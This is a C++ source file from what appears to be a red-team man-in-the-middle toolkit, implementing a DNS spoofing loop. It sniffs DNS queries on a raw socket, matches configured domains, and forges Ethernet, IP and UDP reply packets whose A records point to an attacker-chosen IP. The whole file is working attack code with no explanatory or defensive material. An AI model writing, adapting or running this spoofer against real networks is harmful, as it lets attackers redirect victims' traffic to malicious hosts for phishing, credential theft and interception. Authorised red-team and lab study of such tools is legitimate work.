#include "dns_spoof.h"
#include "utils.h"

#include <sys/socket.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <cstring>
#include <vector>
#include <unordered_map>

namespace redteam::mitm {

#pragma pack(push, 1)
struct DnsHeader {
    uint16_t id;
    uint16_t flags;
    uint16_t qdcount;
    uint16_t ancount;
    uint16_t nscount;
    uint16_t arcount;
};

struct DnsQuestion {
    uint16_t qtype;
    uint16_t qclass;
};

struct DnsAnswer {
    uint16_t name;
    uint16_t type;
    uint16_t class_;
    uint32_t ttl;
    uint16_t rdlength;
};
#pragma pack(pop)

void dns_spoof_loop(const MitmConfig& config, const std::atomic<bool>& stopped) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 0) return;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, config.interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    uint32_t redirect_ip = inet_addr(config.dns_redirect_ip.empty() ? "0.0.0.0" : config.dns_redirect_ip.c_str());

    std::unordered_map<std::string, uint32_t> dns_map;
    for (const auto& host : config.dns_hosts) {
        dns_map[host] = redirect_ip;
    }

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_protocol = htons(ETH_P_ALL);

    uint8_t buffer[65536];

    while (!stopped.load()) {
        fd_set read_fds;
        FD_ZERO(&read_fds);
        FD_SET(sock, &read_fds);

        timeval tv;
        tv.tv_sec = 1;
        tv.tv_usec = 0;

        int sel = select(sock + 1, &read_fds, nullptr, nullptr, &tv);
        if (sel <= 0) continue;

        ssize_t recv_len = recvfrom(sock, buffer, sizeof(buffer), 0, nullptr, nullptr);
        if (recv_len < static_cast<ssize_t>(sizeof(struct ether_header) + sizeof(struct iphdr) + sizeof(struct udphdr))) continue;

        struct ether_header* eth = reinterpret_cast<struct ether_header*>(buffer);
        if (ntohs(eth->ether_type) != ETH_P_IP) continue;

        struct iphdr* ip = reinterpret_cast<struct iphdr*>(buffer + sizeof(struct ether_header));
        if (ip->protocol != IPPROTO_UDP) continue;

        struct udphdr* udp = reinterpret_cast<struct udphdr*>(reinterpret_cast<uint8_t*>(ip) + ip->ihl * 4);
        if (ntohs(udp->dest) != 53) continue;

        uint8_t* dns_data = reinterpret_cast<uint8_t*>(udp) + sizeof(struct udphdr);
        size_t dns_len = ntohs(udp->len) - sizeof(struct udphdr);

        if (dns_len < sizeof(DnsHeader)) continue;

        DnsHeader* dns = reinterpret_cast<DnsHeader*>(dns_data);
        if ((ntohs(dns->flags) & 0x8000) != 0) continue; // Not a query

        // Parse question
        uint8_t* qname = dns_data + sizeof(DnsHeader);
        std::string query_name = parse_dns_name(qname, dns_data, dns_len);
        if (query_name.empty()) continue;

        // Check if we should spoof this domain
        uint32_t spoof_ip = 0;
        for (const auto& [domain, ip_addr] : dns_map) {
            if (query_name.find(domain) != std::string::npos) {
                spoof_ip = ip_addr;
                break;
            }
        }

        if (spoof_ip == 0) continue;

        // Build response
        std::vector<uint8_t> response = build_dns_response(dns_data, dns_len, query_name, spoof_ip);

        // Build packet
        size_t ip_total_len = sizeof(struct ether_header) + sizeof(struct iphdr) + sizeof(struct udphdr) + response.size();
        std::vector<uint8_t> packet(ip_total_len);

        struct ether_header* resp_eth = reinterpret_cast<struct ether_header*>(packet.data());
        memcpy(resp_eth->ether_dhost, eth->ether_shost, 6);
        memcpy(resp_eth->ether_shost, attacker_mac, 6);
        resp_eth->ether_type = htons(ETH_P_IP);

        struct iphdr* resp_ip = reinterpret_cast<struct iphdr*>(packet.data() + sizeof(struct ether_header));
        resp_ip->version = 4;
        resp_ip->ihl = 5;
        resp_ip->tos = 0;
        resp_ip->tot_len = htons(sizeof(struct iphdr) + sizeof(struct udphdr) + response.size());
        resp_ip->id = htons(rand() & 0xFFFF);
        resp_ip->frag_off = 0;
        resp_ip->ttl = 64;
        resp_ip->protocol = IPPROTO_UDP;
        resp_ip->check = 0;
        resp_ip->saddr = ip->daddr;
        resp_ip->daddr = ip->saddr;
        resp_ip->check = checksum(reinterpret_cast<uint16_t*>(resp_ip), sizeof(struct iphdr));

        struct udphdr* resp_udp = reinterpret_cast<struct udphdr*>(reinterpret_cast<uint8_t*>(resp_ip) + sizeof(struct iphdr));
        resp_udp->source = udp->dest;
        resp_udp->dest = udp->source;
        resp_udp->len = htons(sizeof(struct udphdr) + response.size());
        resp_udp->check = 0;

        memcpy(packet.data() + sizeof(struct ether_header) + sizeof(struct iphdr) + sizeof(struct udphdr),
               response.data(), response.size());

        // UDP checksum (optional, set to 0)
        struct pseudo_header {
            uint32_t src;
            uint32_t dst;
            uint8_t zero;
            uint8_t proto;
            uint16_t len;
        } psh;
        psh.src = resp_ip->saddr;
        psh.dst = resp_ip->daddr;
        psh.zero = 0;
        psh.proto = IPPROTO_UDP;
        psh.len = resp_udp->len;

        uint32_t sum = 0;
        uint16_t* ptr = reinterpret_cast<uint16_t*>(&psh);
        for (int i = 0; i < sizeof(psh) / 2; ++i) sum += ptr[i];
        ptr = reinterpret_cast<uint16_t*>(resp_udp);
        for (size_t i = 0; i < (sizeof(struct udphdr) + response.size()) / 2; ++i) sum += ptr[i];
        if ((sizeof(struct udphdr) + response.size()) % 2) sum += *reinterpret_cast<uint8_t*>(ptr + (sizeof(struct udphdr) + response.size()) / 2);
        sum = (sum >> 16) + (sum & 0xFFFF);
        sum += (sum >> 16);
        resp_udp->check = ~sum;

        sendto(sock, packet.data(), packet.size(), 0,
               reinterpret_cast<const struct sockaddr*>(&addr), sizeof(addr));
    }

    close(sock);
}

std::string parse_dns_name(const uint8_t* data, const uint8_t* base, size_t len) {
    std::string name;
    const uint8_t* ptr = data;
    bool first = true;

    while (ptr < base + len && *ptr != 0) {
        if (*ptr & 0xC0) {
            // Compression pointer
            uint16_t offset = ntohs(*reinterpret_cast<const uint16_t*>(ptr)) & 0x3FFF;
            if (offset >= len) break;
            std::string rest = parse_dns_name(base + offset, base, len);
            name += rest;
            break;
        }

        uint8_t label_len = *ptr++;
        if (ptr + label_len > base + len) break;

        if (!first) name += ".";
        first = false;
        name.append(reinterpret_cast<const char*>(ptr), label_len);
        ptr += label_len;
    }

    return name;
}

std::vector<uint8_t> build_dns_response(const uint8_t* query, size_t query_len,
                                         const std::string& qname, uint32_t spoof_ip) {
    DnsHeader* dns = reinterpret_cast<DnsHeader*>(const_cast<uint8_t*>(query));
    std::vector<uint8_t> response(query_len + 16); // Extra space for answer
    memcpy(response.data(), query, query_len);

    DnsHeader* resp = reinterpret_cast<DnsHeader*>(response.data());
    resp->flags = htons(0x8180); // Standard response, no error
    resp->ancount = htons(1);

    // Find end of question section
    size_t offset = sizeof(DnsHeader);
    while (offset < response.size() && response[offset] != 0) {
        if (response[offset] & 0xC0) { offset += 2; break; }
        offset += 1 + response[offset];
    }
    offset += 1; // Null terminator
    offset += 4; // QTYPE + QCLASS

    // Add answer
    uint16_t* name_ptr = reinterpret_cast<uint16_t*>(response.data() + offset);
    *name_ptr = htons(0xC00C); // Pointer to question name
    offset += 2;

    uint16_t* type = reinterpret_cast<uint16_t*>(response.data() + offset);
    *type = htons(1); // A record
    offset += 2;

    uint16_t* class_ = reinterpret_cast<uint16_t*>(response.data() + offset);
    *class_ = htons(1); // IN class
    offset += 2;

    uint32_t* ttl = reinterpret_cast<uint32_t*>(response.data() + offset);
    *ttl = htonl(300); // 5 min TTL
    offset += 4;

    uint16_t* rdlength = reinterpret_cast<uint16_t*>(response.data() + offset);
    *rdlength = htons(4);
    offset += 2;

    uint32_t* rdata = reinterpret_cast<uint32_t*>(response.data() + offset);
    *rdata = spoof_ip;
    offset += 4;

    response.resize(offset);
    return response;
}

} // namespace redteam::mitm